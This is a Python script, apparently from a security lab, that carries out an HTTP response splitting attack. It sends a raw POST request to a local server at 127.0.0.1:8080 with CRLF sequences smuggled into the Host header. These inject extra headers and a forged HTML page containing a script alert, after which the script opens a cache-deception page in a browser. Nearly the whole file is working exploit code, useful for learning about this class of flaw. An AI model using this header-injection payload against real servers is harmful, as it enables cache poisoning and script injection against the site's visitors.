#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the HTTP response splitting exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from socket import socket
payload = 'Connection%3A%20close%0D%0AContent-Type%3A%20text/html%3Bcharset%3Dutf-8%0D%0AContent-Length%3A%20441%0D%0A%0D%0A%3C%21DOCTYPE%20HTML%3E%0A%3Chtml%20lang%3D%22en%22%3E%0A%20%20%20%20%3Chead%3E%0A%20%20%20%20%20%20%20%20%3Cmeta%20charset%3D%22utf-8%22%3E%0A%20%20%20%20%20%20%20%20%3Cstyle%20type%3D%22text/css%22%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%3Aroot%20%7B%0A%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20color-scheme%3A%20light%20dark%3B%0A%20%20%20%20%20%20%20%20%20%20%20%20%7D%0A%20%20%20%20%20%20%20%20%3C/style%3E%0A%20%20%20%20%20%20%20%20%3Ctitle%3EInfected%20page%3C/title%3E%0A%20%20%20%20%3C/head%3E%0A%20%20%20%20%3Cbody%3E%0A%20%20%20%20%20%20%20%20%3Ch1%3EInfected%20page%3C/h1%3E%0A%20%20%20%20%20%20%20%20%3Cscript%3Ealert%28%22Infected%20page%22%29%3C/script%3E%0A%20%20%20%20%20%20%20%20%3Cp%3EInfected%20by%20bad%20hacker%3C/p%3E%0A%20%20%20%20%20%20%20%20%3Cp%3EBlackhat%20is%20your%20nightmare%3C/p%3E%0A%20%20%20%20%3C/body%3E%0A%3C/html%3E%0A'
s = socket()
s.connect(("127.0.0.1", 8080))
s.sendall(b'POST / HTTP/1.0\r\nHost: test%0D%0A' + payload.encode() + b'%0D%0A%0D%0AHTTP/1.0 200 OK\r\n\r\n')
s.recv(4096)
s.close()

# Open 'http://127.0.0.1:8080/' 404 page with POST method

from webbrowser import open
open("http://127.0.0.1:8080/csrf_cache_deception.html")